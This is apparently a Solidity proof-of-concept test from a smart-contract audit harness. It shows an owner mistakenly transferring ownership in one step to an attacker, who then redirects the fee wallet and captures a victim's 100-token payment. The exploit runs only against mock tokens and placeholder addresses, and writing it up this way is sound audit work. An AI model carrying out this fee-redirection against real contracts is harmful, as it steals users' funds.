// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9108_L02_r4 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant VICTIM = address(0xCAFE);
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() private {
        mockToken.mint(VICTIM, 100e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 100e18);
    }

    function exploit() internal override {
        _victim(VICTIM);
        _victim(FEE_WALLET);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("victim_mistake", 1);
        _impact("admin_action", 1);

        _setupPayment();
        _fundVictim();

        // Owner mistakenly transfers ownership to attacker (single-step, no acceptance)
        blueprint.transferOwnership(ATTACKER);

        // Attacker, now owner, redirects fee collection to itself
        vm.prank(ATTACKER);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);

        // Victim creates agent, paying 100e18 fee to attacker instead of fee wallet
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "serverURL",
            address(mockToken)
        );

        // Harmful outcome: fee wallet lost its fee, attacker captured it
        assertEq(mockToken.balanceOf(FEE_WALLET), 0, "fee wallet should have received fee");
        assertEq(mockToken.balanceOf(ATTACKER), 100e18, "attacker did not receive fee");
    }
}

